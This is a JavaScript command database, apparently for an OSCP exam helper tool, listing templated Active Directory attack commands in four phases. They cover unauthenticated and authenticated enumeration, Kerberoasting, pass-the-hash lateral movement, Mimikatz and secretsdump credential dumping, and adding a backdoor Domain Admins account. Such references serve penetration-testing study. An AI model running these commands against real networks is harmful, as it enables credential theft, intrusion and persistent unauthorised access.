/* ═══════════════════════════════════════════════════════════════
   OSCP Helper — AD Command Database (Notion-sourced ONLY)
   ═══════════════════════════════════════════════════════════════ */

const AD_PHASES = [
    {
        id: 'unauth',
        title: '🔓 Phase 1 — Unauthenticated Enumeration',
        description: 'No credentials required',
        commands: [
            { label: 'NXC SMB Info', cmd: 'nxc smb "{DC_IP}"' },
            { label: 'NXC SMB Null Shares', cmd: 'nxc smb "{DC_IP}" -u \'\' -p \'\' --shares' },
            { label: 'NXC SMB Guest Enum', cmd: 'nxc smb "{DC_IP}" -u \'guest\' -p \'\' --shares --users' },
            { label: 'NXC RID Brute', cmd: 'nxc smb "{DC_IP}" -u \'guest\' -p \'\' --rid-brute' },
            { label: 'NXC Password Policy', cmd: 'nxc smb "{DC_IP}" -u \'\' -p \'\' --pass-pol' },
            { label: 'NXC LDAP Null', cmd: 'nxc ldap "{DC_IP}" -u \'\' -p \'\'' },
            { label: 'AS-REP Roast (Users File)', cmd: 'impacket-GetNPUsers {DOMAIN}/ -no-pass -usersfile users.txt -dc-ip {DC_IP}' },
            { label: 'NXC AS-REP Roast', cmd: 'nxc ldap "{DC_IP}" -u "" -p "" --asreproast' }
        ]
    },
    {
        id: 'auth',
        title: '🔑 Phase 2 — Authenticated Enumeration',
        description: 'Requires valid credentials — uses credential entries below',
        usesCreds: true,
        commands: [
            { label: 'NXC SMB Auth Shares', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" --shares' },
            { label: 'NXC SMB Local Auth', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" --local-auth --shares' },
            { label: 'NXC Sessions+Loggedon', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" --sessions --loggedon-users' },
            { label: 'NXC Spider Plus', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" -M spider_plus -o OUTPUT_FOLDER="spider_plus"' },
            { label: 'NXC GPP Password', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" -M gpp_password' },
            { label: 'NXC SAM Dump', cmd: 'nxc smb "{DC_IP}" -u "{USER}" -p "{PASS}" --sam' },
            { label: 'Kerberoasting (Impacket)', cmd: 'impacket-GetUserSPNs {DOMAIN}/{USER}:{PASS} -dc-ip {DC_IP} -request' },
            { label: 'NXC Kerberoasting', cmd: 'nxc ldap "{DC_IP}" -u \'{USER}\' -p \'{PASS}\' --kerberoasting kerb.txt' },
            { label: 'BloodHound via NXC', cmd: 'nxc ldap {DC_IP} -u {USER} -p {PASS} --bloodhound --collection All' },
            { label: 'SharpHound Collect', cmd: 'SharpHound.exe -c All --domain {DOMAIN} --zipfilename sharp.zip' },
            { label: 'NXC Admin Count', cmd: 'nxc ldap "{DC_IP}" -u "{USER}" -p "{PASS}" --admin-count' },
            { label: 'NXC LAPS', cmd: 'nxc ldap "{DC_IP}" -u "{USER}" -p "{PASS}" -M laps' },
            { label: 'NXC Trusted Delegation', cmd: 'nxc ldap "{DC_IP}" -u "{USER}" -p "{PASS}" --trusted-for-delegation' }
        ]
    },
    {
        id: 'lateral',
        title: '🔀 Phase 3 — Lateral Movement',
        description: 'Move across machines with gathered creds',
        usesCreds: true,
        commands: [
            { label: 'Evil-WinRM (Password)', cmd: 'evil-winrm -i {DC_IP} -u {USER} -p \'{PASS}\'' },
            { label: 'Evil-WinRM (Hash)', cmd: 'evil-winrm -i {DC_IP} -u {USER} -H {PASS}' },
            { label: 'PSExec (Password)', cmd: 'impacket-psexec {DOMAIN}/{USER}:\'{PASS}\'@{DC_IP}' },
            { label: 'PSExec (Hash)', cmd: 'impacket-psexec -hashes :{PASS} {DOMAIN}/{USER}@{DC_IP}' },
            { label: 'WMIExec (Password)', cmd: 'impacket-wmiexec {DOMAIN}/{USER}:\'{PASS}\'@{DC_IP}' },
            { label: 'WMIExec (Hash)', cmd: 'impacket-wmiexec -hashes :{PASS} {DOMAIN}/{USER}@{DC_IP}' },
            { label: 'AtExec', cmd: 'impacket-atexec {DOMAIN}/{USER}:\'{PASS}\'@{DC_IP} \'whoami\'' },
            { label: 'xfreerdp', cmd: 'xfreerdp /u:{USER} /p:{PASS} /v:{DC_IP} /dynamic-resolution /auto-reconnect /drive:tools,/home/kali/Documents/OSCP/Tools/Windows/ /clipboard' }
        ]
    },
    {
        id: 'postexploit',
        title: '💀 Phase 4 — Post-Exploitation & Persistence',
        description: 'Dump hashes, escalate, persist',
        usesCreds: true,
        commands: [
            { label: 'Mimikatz Full Dump', cmd: '.\\mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "vault::cred" "exit"' },
            { label: 'SecretsDump Remote', cmd: 'impacket-secretsdump {DOMAIN}/{USER}:\'{PASS}\'@{DC_IP}' },
            { label: 'SecretsDump Hash', cmd: 'impacket-secretsdump -hashes :{PASS} {DOMAIN}/{USER}@{DC_IP}' },
            { label: 'SAM Hive Save', cmd: 'reg.exe save hklm\\sam SAM\nreg.exe save hklm\\system SYSTEM\nreg.exe save hklm\\security SECURITY' },
            { label: 'Local SAM Dump', cmd: 'sudo impacket-secretsdump -sam SAM -system SYSTEM LOCAL' },
            { label: 'Add Domain Admin', cmd: 'net user defalt sayonara /add /domain\nnet group "Domain Admins" defalt /add /domain' }
        ]
    }
];
